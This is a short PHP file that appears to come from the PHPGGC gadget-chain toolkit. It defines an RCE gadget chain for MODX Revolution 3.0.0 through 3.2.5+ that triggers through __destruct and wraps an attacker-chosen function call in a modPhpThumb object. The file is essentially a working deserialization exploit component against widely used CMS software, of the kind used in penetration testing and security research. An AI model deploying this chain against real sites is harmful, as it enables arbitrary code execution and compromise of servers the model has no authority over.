<?php

namespace GadgetChain\MODX;

class RCE1 extends \PHPGGC\GadgetChain\RCE\FunctionCall
{
    public static $version = '3.0.0 <= 3.2.5+';
    public static $vector = '__destruct';
    public static $author = 'Valentin Lobstein (Chocapikk)';
    public static $information = 'Uses symfony/console and aws/aws-sdk-php, both installed by MODX Revolution 3.';

    public function generate(array $parameters)
    {
        return new \MODX\Revolution\modPhpThumb(
            $parameters['function'],
            $parameters['parameter']
        );
    }
}
